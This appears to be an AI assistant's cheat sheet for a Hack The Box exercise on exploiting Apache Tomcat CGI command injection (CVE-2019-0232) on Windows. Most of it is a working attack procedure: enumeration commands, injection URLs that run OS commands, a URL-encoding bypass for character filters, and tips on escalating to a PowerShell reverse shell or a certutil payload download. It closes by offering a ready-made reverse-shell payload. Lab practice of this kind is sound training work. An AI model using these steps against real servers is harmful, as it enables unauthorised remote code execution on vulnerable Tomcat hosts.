Here is a simplified, highly actionable cheat sheet for **Attacking Tomcat CGI (CVE-2019-0232)**, tailored for your Hack The Box studies.

---

# 🛡️ Cheat Sheet: Tomcat CGI RCE (CVE-2019-0232)
https://github.com/yuzuki-ayanami/CVE-2019-0232

### 📌 Vulnerability Summary
- **What it is**: Remote Code Execution (RCE) via Command Injection in the Tomcat CGI Servlet.
- **Condition**: Only affects **Windows** systems where `enableCmdLineArguments` is set to `true`.
- **Affected Versions**: Tomcat 9.0.0.M1–9.0.17, 8.5.0–8.5.39, 7.0.0–7.0.93.
- **How it works**: The CGI servlet fails to validate input from the URL query string, allowing attackers to append OS commands using the `&` separator.

---

### 🔍 Step 1: Enumeration
**1. Scan for Tomcat & Windows Indicators**
Look for port `8080` (Tomcat) and Windows ports (`135`, `139`, `445`, `5985`).
```bash
nmap -p- -sC -sV -Pn <TARGET_IP> --open
```

**2. Fuzz for CGI Scripts**
CGI scripts are usually in the `/cgi/` directory. On Windows, look for `.bat` or `.cmd` extensions.
```bash
# Test for .bat files (Most common on Windows)
ffuf -w /usr/share/dirb/wordlists/common.txt -u http://<TARGET_IP>:8080/cgi/FUZZ.bat

# Test for .cmd files (If .bat fails)
ffuf -w /usr/share/dirb/wordlists/common.txt -u http://<TARGET_IP>:8080/cgi/FUZZ.cmd
```
*✅ Success Indicator: A `200 OK` status code (e.g., finding `welcome.bat`).*

---

### 💥 Step 2: Exploitation
**1. Basic Command Injection Test**
Append `&` followed by a simple command to the discovered script.
```text
http://<TARGET_IP>:8080/cgi/welcome.bat?&dir
```

**2. Check Environment Variables**
If basic commands fail, check the environment to understand the server's state.
```text
http://<TARGET_IP>:8080/cgi/welcome.bat?&set
```
*⚠️ **CRITICAL HTB NOTE**: The output of `set` will likely show that the `PATH` variable is **unset**. This means you cannot just type `whoami`; you must use the **absolute path** to the executable.*

**3. Execute Commands with Absolute Paths**
```text
http://<TARGET_IP>:8080/cgi/welcome.bat?&c:\windows\system32\whoami.exe
```

**4. Bypassing Character Filters (URL Encoding)**
Newer patched versions of Tomcat block special characters (like `\` or `:`). If you get an "invalid character" error, **URL-encode** your absolute path.
- `c:\windows\system32\whoami.exe` 
- **URL Encoded**: `c%3A%5Cwindows%5Csystem32%5Cwhoami.exe`

**Final Exploit URL:**
```text
http://<TARGET_IP>:8080/cgi/welcome.bat?&c%3A%5Cwindows%5Csystem32%5Cwhoami.exe
```

---

### 💡 Pro Tips for HTB
1. **Always check `?&set` first**: It saves massive amounts of time by immediately telling you that you need to use full file paths.
2. **URL Encoding is your friend**: If a command works in theory but Tomcat throws a `500 Internal Server Error` or "invalid character", run your payload through a URL encoder (like `curl --data-urlencode` or CyberChef) before sending it.
3. **Getting a Shell**: Once you confirm RCE with `whoami.exe`, URL-encode a PowerShell reverse shell command or use `certutil` to download a payload, as standard bash reverse shells will not work on Windows.

Let me know if you want a quick URL-encoded PowerShell reverse shell payload to complete this exploit!